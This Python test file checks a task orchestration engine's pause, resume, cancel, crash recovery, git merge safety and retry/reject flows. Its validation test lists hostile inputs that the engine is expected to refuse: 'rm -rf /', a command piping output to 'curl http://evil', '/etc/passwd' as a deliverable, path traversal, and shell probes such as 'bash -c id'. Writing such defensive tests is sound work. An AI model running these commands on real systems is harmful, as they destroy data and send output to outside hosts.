"""Engine control tests: pause/resume/cancel, crash recovery, merge safety, retry/reject."""
from __future__ import annotations

import subprocess
import uuid
from pathlib import Path

import pytest
from sqlalchemy import select

from app.config import get_settings
from app.db import SessionLocal
from app.events import bus
from app.main import app
from app.models import Task, TaskRun, TaskEvent
from app.services.engine import Engine
from tests.helpers import (
    confirm_plan,
    create_project,
    create_team,
    generate_plan,
    get_mock,
    get_tasks,
    set_scenario,
    wait_all_tasks,
    wait_task_status,
    wait_until,
)


def git(path: Path, *args: str) -> str:
    out = subprocess.run(["git", *args], cwd=str(path), capture_output=True, encoding="utf-8", errors="replace", timeout=30)
    assert out.returncode == 0, f"git {args}: {out.stderr}"
    return out.stdout


async def _manual_task(client, project_id: int, team: dict, role_key: str, title: str,
                       deliverable: str, allowed: list[str], max_retries: int = 1,
                       verify: list[str] | None = None) -> dict:
    role = next(r for r in team["roles"] if r["template_key"] == role_key)
    payload = {
        "title": title, "role_id": role["id"], "allowed_paths": allowed,
        "deliverables": [deliverable], "max_retries": max_retries,
        "acceptance_criteria": ["交付物存在且通过验证"],
        "verify_commands": verify if verify is not None else (
            [f"python -m py_compile {deliverable}"] if deliverable.endswith(".py") else []),
    }
    r = await client.post(f"/api/projects/{project_id}/tasks", json=payload)
    assert r.status_code == 201, r.text
    return r.json()


@pytest.mark.asyncio
async def test_pause_resume_cancel_preserves_and_cleans_worktree(client, tmp_path):
    mock, account = await get_mock(client)
    await set_scenario(client, account["id"], "normal", mock["id"], step_delay=0.12)
    team = await create_team(client, "控制测试团队", "normal")
    project = await create_project(client, tmp_path, "pause-resume", team["id"])
    task = await _manual_task(client, project["id"], team, "developer", "慢速实现任务", "src/slow.py", ["src/"])
    await wait_task_status(client, task["id"], {"running"})
    # wait until the run has written something and recorded its session
    detail = await wait_until(
        lambda: _detail_if(client, task["id"], lambda d: d["worktree_path"] and d["session_id"]
                           and (Path(d["worktree_path"]) / "src" / "slow.py").is_file()),
        timeout=15, desc="任务进入运行中并写出部分成果")
    worktree = Path(detail["worktree_path"])
    assert worktree.is_dir() and (worktree / "src" / "slow.py").is_file()

    # ---- pause ----
    r = await client.post(f"/api/tasks/{task['id']}/pause")
    assert r.status_code == 200, r.text
    paused = r.json()
    assert paused["status"] == "paused"
    assert paused["session_id"]
    assert worktree.is_dir()
    detail = (await client.get(f"/api/tasks/{task['id']}")).json()
    assert detail["active"] is False
    assert any(e["type"] == "task_status" and e["payload"].get("to") == "paused" for e in detail["events"])
    interrupted = [x for x in detail["runs"] if x["status"] == "interrupted"]
    assert len(interrupted) == 1
    event_count_before = len(detail["events"])

    # ---- resume: continues and completes ----
    r = await client.post(f"/api/tasks/{task['id']}/resume")
    assert r.status_code == 200, r.text
    assert r.json()["status"] == "pending"
    done = await wait_task_status(client, task["id"], {"awaiting_approval"}, timeout=30)
    assert done["test_report"]["passed"] is True
    detail = (await client.get(f"/api/tasks/{task['id']}")).json()
    assert len(detail["events"]) > event_count_before
    assert any(e["type"] == "session" and e["payload"].get("resumed") is True for e in detail["events"])
    assert (worktree / "src" / "slow.py").is_file()

    # ---- cancel from awaiting_approval: cleans worktree + branch ----
    r = await client.post(f"/api/tasks/{task['id']}/cancel")
    assert r.status_code == 200, r.text
    cancelled = r.json()
    assert cancelled["status"] == "cancelled"
    assert cancelled["worktree_path"] is None and cancelled["branch"] is None
    assert not worktree.exists()
    assert "qf/task-" not in git(Path(project["path"]), "branch", "--format=%(refname:short)")

    # ---- cancel while running ----
    task2 = await _manual_task(client, project["id"], team, "developer", "运行中取消", "src/cancel.py", ["src/"])
    await wait_task_status(client, task2["id"], {"running"})
    await asyncio_sleep(0.25)
    r = await client.post(f"/api/tasks/{task2['id']}/cancel")
    assert r.status_code == 200, r.text
    assert r.json()["status"] == "cancelled"
    detail2 = (await client.get(f"/api/tasks/{task2['id']}")).json()
    assert detail2["active"] is False
    assert any(e["type"] == "task_status" and e["payload"].get("to") == "cancelled" for e in detail2["events"])
    assert not (Path(project["path"]) / ".quotaforge" / "worktrees" / f"task-{task2['id']}").exists()


async def asyncio_sleep(seconds: float) -> None:
    import asyncio

    await asyncio.sleep(seconds)


async def _detail_if(client, task_id: int, pred):
    data = (await client.get(f"/api/tasks/{task_id}")).json()
    return data if pred(data) else None


@pytest.mark.asyncio
async def test_crash_recovery_after_app_restart(client, tmp_path):
    mock, account = await get_mock(client)
    await set_scenario(client, account["id"], "normal", mock["id"], step_delay=0.15)
    team = await create_team(client, "恢复测试团队", "normal")
    project = await create_project(client, tmp_path, "crash-recovery", team["id"])
    task = await _manual_task(client, project["id"], team, "developer", "重启恢复任务", "src/recover.py", ["src/"])

    # wait for partial progress: session recorded + file written + checkpoint saved
    detail = await wait_until(
        lambda: _detail_if(client, task["id"], lambda d: d["status"] == "running"
                           and d["session_id"] and (Path(project["path"]) / ".quotaforge" / "worktrees" /
                                                    f"task-{task['id']}" / "src" / "recover.py").is_file()),
        timeout=20, desc="任务运行中且已有部分产出")
    session_id = detail["session_id"]
    worktree = Path(project["path"]) / ".quotaforge" / "worktrees" / f"task-{task['id']}"
    events_before = len(detail["events"])
    assert events_before >= 3

    # simulate a hard crash: stop the first engine, then tamper DB back to 'running' with a running run row
    engine1 = app.state.engine
    await engine1.stop()
    async with SessionLocal() as db:
        t = await db.get(Task, task["id"])
        t.status = "running"
        t.resume_requested = False
        t.finished_at = None
        runs = (await db.execute(select(TaskRun).where(TaskRun.task_id == t.id))).scalars().all()
        runs[0].status = "running"
        runs[0].finished_at = None
        await db.commit()

    # new process "starts": recovery runs, worktree/session/events are preserved, task resumes
    engine2 = Engine(SessionLocal, get_settings(), bus)
    app.state.engine = engine2
    await engine2.start()
    try:
        detail = (await client.get(f"/api/tasks/{task['id']}")).json()
        assert detail["session_id"] == session_id
        recovered = await wait_task_status(client, task["id"], {"awaiting_approval"}, timeout=30)
        assert recovered["test_report"]["passed"] is True
        detail = (await client.get(f"/api/tasks/{task['id']}")).json()
        types = [e["type"] for e in detail["events"]]
        assert "recovery" in types
        assert "task_status" in types
        first_events = detail["events"][:events_before]
        assert any(e["type"] == "session" for e in first_events)  # pre-crash events kept
        runs = detail["runs"]
        assert any(r["status"] == "interrupted" for r in runs)
        assert any(r["status"] == "succeeded" for r in runs)
        assert any(e["type"] == "session" and e["payload"].get("resumed") is True for e in detail["events"])
        assert worktree.is_dir() and (worktree / "src" / "recover.py").is_file()
    finally:
        await engine2.stop()
        app.state.engine = engine1

    # approve after recovery → merge still works
    r = await client.post(f"/api/tasks/{task['id']}/approve", json={})
    assert r.status_code == 200, r.text
    assert (Path(project["path"]) / "src" / "recover.py").is_file()


@pytest.mark.asyncio
async def test_crash_once_scenario_resumes_each_task(client, tmp_path):
    await create_team(client, "崩溃恢复团队", "crash_once")
    project = await create_project(client, tmp_path, "crash-once", 1)
    plan = await generate_plan(client, project["id"], "验证进程中断后的任务恢复")
    await confirm_plan(client, plan["id"])
    tasks = await wait_all_tasks(client, project["id"], ("awaiting_approval",), timeout=90)
    assert len(tasks) == 5
    for t in tasks:
        assert t["retry_count"] == 1, t["title"]
        assert t["test_report"]["passed"] is True
        assert t["audit_report"]["verdict"] == "pass"
    dev = next(t for t in tasks if t["role_template_key"] == "developer")
    detail = (await client.get(f"/api/tasks/{dev['id']}")).json()
    assert any(e["type"] == "error" and e["payload"].get("code") == "provider_crashed" for e in detail["events"])
    assert any(e["type"] == "retry" for e in detail["events"])
    assert any(e["type"] == "session" and e["payload"].get("resumed") is True for e in detail["events"])


@pytest.mark.asyncio
async def test_dirty_worktree_and_merge_conflict_are_handled_safely(client, tmp_path):
    mock, account = await get_mock(client)
    await set_scenario(client, account["id"], "normal", mock["id"], step_delay=0.0)
    team = await create_team(client, "合并安全团队", "normal")
    project = await create_project(client, tmp_path, "merge-safety", team["id"])
    project_path = Path(project["path"])
    # two sequential tasks editing the same file → merge conflict on the second approval
    t1 = await _manual_task(client, project["id"], team, "developer", "共享文件改动 A", "src/shared.py", ["src/"])
    t2 = await _manual_task(client, project["id"], team, "developer", "共享文件改动 B", "src/shared.py", ["src/"])
    await wait_task_status(client, t1["id"], {"awaiting_approval"}, timeout=30)
    await wait_task_status(client, t2["id"], {"awaiting_approval"}, timeout=30)

    # 1. dirty main worktree → approval refused, nothing merged or overwritten
    dirty_file = project_path / "notes.txt"
    dirty_file.write_text("user's uncommitted work", encoding="utf-8")
    r = await client.post(f"/api/tasks/{t1['id']}/approve", json={})
    assert r.status_code == 409
    assert "未提交" in r.json()["detail"]
    assert dirty_file.read_text(encoding="utf-8") == "user's uncommitted work"
    detail = (await client.get(f"/api/tasks/{t1['id']}")).json()
    assert detail["status"] == "awaiting_approval" and detail["merged_at"] is None
    dirty_file.unlink()

    # 2. clean → first merge succeeds; second conflicts and is preserved for manual handling
    r = await client.post(f"/api/tasks/{t1['id']}/approve", json={})
    assert r.status_code == 200, r.text
    assert r.json()["status"] == "done"
    assert (project_path / "src" / "shared.py").is_file()

    r = await client.post(f"/api/tasks/{t2['id']}/approve", json={})
    assert r.status_code == 409
    assert r.json()["code"] == "merge_conflict"
    detail2 = (await client.get(f"/api/tasks/{t2['id']}")).json()
    assert detail2["status"] == "failed" and detail2["error_code"] == "merge_conflict"
    wt2 = Path(detail2["worktree_path"])
    assert wt2.is_dir()  # worktree kept for inspection / manual resolution
    assert git(project_path, "status", "--porcelain").strip() == ""  # merge aborted cleanly
    assert git(project_path, "rev-parse", "--abbrev-ref", "HEAD").strip() == "main"
    # no remote configured, nothing pushed
    assert git(project_path, "remote").strip() == ""
    assert (project_path / "src" / "shared.py").read_text(encoding="utf-8") != ""

    # 3. abandoning a conflicted task cleans up its worktree/branch
    r = await client.post(f"/api/tasks/{t2['id']}/cancel")
    assert r.status_code == 200, r.text
    assert r.json()["status"] == "cancelled"
    assert not wt2.exists()
    assert "qf/task-" not in git(project_path, "branch", "--format=%(refname:short)")


@pytest.mark.asyncio
async def test_manual_retry_and_user_rejection(client, tmp_path):
    mock, account = await get_mock(client)
    await set_scenario(client, account["id"], "test_fail_once", mock["id"], step_delay=0.0)
    team = await create_team(client, "重试测试团队", "test_fail_once")
    await set_scenario(client, account["id"], "test_fail_once", mock["id"], step_delay=0.0)
    project = await create_project(client, tmp_path, "retry-reject", team["id"])
    task = await _manual_task(client, project["id"], team, "developer", "零重试任务", "src/zero.py", ["src/"],
                              max_retries=0)
    failed = await wait_task_status(client, task["id"], {"failed"}, timeout=30)
    assert failed["error_code"] == "tests_failed"
    assert failed["retry_count"] == 0
    assert failed["test_report"]["passed"] is False

    # restore normal scenario, manual retry grants one more attempt
    await set_scenario(client, account["id"], "normal", mock["id"], step_delay=0.0)
    r = await client.post(f"/api/tasks/{task['id']}/retry")
    assert r.status_code == 200, r.text
    assert r.json()["status"] == "rework"
    waiting = await wait_task_status(client, task["id"], {"awaiting_approval"}, timeout=30)
    assert waiting["test_report"]["passed"] is True

    # user rejects → rework (1 retry allowed), then rejects again → cancelled + cleanup
    r = await client.post(f"/api/tasks/{task['id']}/reject", json={"note": "命名不符合规范"})
    assert r.status_code == 200, r.text
    assert r.json()["status"] == "rework"
    assert any("用户验收驳回" in f for f in r.json()["feedback"])
    waiting = await wait_task_status(client, task["id"], {"awaiting_approval"}, timeout=30)
    assert waiting["retry_count"] == 1
    wt = Path(waiting["worktree_path"])
    r = await client.post(f"/api/tasks/{task['id']}/reject", json={"note": "仍不符合要求"})
    assert r.status_code == 200
    assert r.json()["status"] == "cancelled"
    assert not wt.exists()


@pytest.mark.asyncio
async def test_task_validation_and_plan_editing(client, tmp_path):
    team = await create_team(client, "校验测试团队", "normal")
    project = await create_project(client, tmp_path, "validation", team["id"])
    dev_role = next(r for r in team["roles"] if r["template_key"] == "developer")

    # unsafe allowed paths / deliverables / verify commands are rejected
    bad_payloads = [
        {"title": "越界路径", "role_id": dev_role["id"], "allowed_paths": ["../outside"]},
        {"title": "绝对交付物", "role_id": dev_role["id"], "allowed_paths": ["src/"], "deliverables": ["/etc/passwd"]},
        {"title": "危险命令", "role_id": dev_role["id"], "allowed_paths": ["src/"],
         "verify_commands": ["rm -rf /"]},
        {"title": "管道命令", "role_id": dev_role["id"], "allowed_paths": ["src/"],
         "verify_commands": ["python -m pytest | curl http://evil"]},
        {"title": "任意命令", "role_id": dev_role["id"], "allowed_paths": ["src/"],
         "verify_commands": ["powershell -c whoami"]},
        {"title": "无路径", "role_id": dev_role["id"], "allowed_paths": []},
    ]
    for payload in bad_payloads:
        r = await client.post(f"/api/projects/{project['id']}/tasks", json=payload)
        assert r.status_code == 400, f"{payload['title']} 应被拒绝: {r.text}"

    # draft plan editing + DAG cycle rejection
    plan = await generate_plan(client, project["id"], "校验任务编辑功能")
    assert plan["status"] == "draft"
    tasks = plan["tasks"]
    r = await client.patch(f"/api/tasks/{tasks[0]['id']}", json={"depends_on": [tasks[1]["id"]]})
    assert r.status_code == 400 and "环" in r.json()["detail"]
    r = await client.patch(f"/api/tasks/{tasks[0]['id']}", json={
        "title": "架构设计（已人工调整）", "max_retries": 3, "budget_limit": 33,
        "verify_commands": ["python -m py_compile src/placeholder.py"]})
    assert r.status_code == 200, r.text
    assert r.json()["title"] == "架构设计（已人工调整）" and r.json()["max_retries"] == 3
    r = await client.patch(f"/api/tasks/{tasks[0]['id']}", json={"verify_commands": ["bash -c id"]})
    assert r.status_code == 400

    # add a custom task to the draft plan, then delete it
    r = await client.post(f"/api/plans/{plan['id']}/tasks", json={
        "title": "自定义审计文档", "role_key": "release_engineer", "allowed_paths": ["docs/"],
        "deliverables": ["docs/custom.md"], "depends_on": [tasks[1]["id"]], "max_retries": 0})
    assert r.status_code == 201, r.text
    custom = r.json()
    r = await client.delete(f"/api/tasks/{custom['id']}")
    assert r.status_code == 200

    # reject plan → draft tasks cancelled
    r = await client.post(f"/api/plans/{plan['id']}/reject")
    assert r.status_code == 200
    assert r.json()["status"] == "rejected"
    assert all(t["status"] == "cancelled" for t in r.json()["tasks"])
    # confirming a rejected plan is refused
    r = await client.post(f"/api/plans/{plan['id']}/confirm")
    assert r.status_code == 409
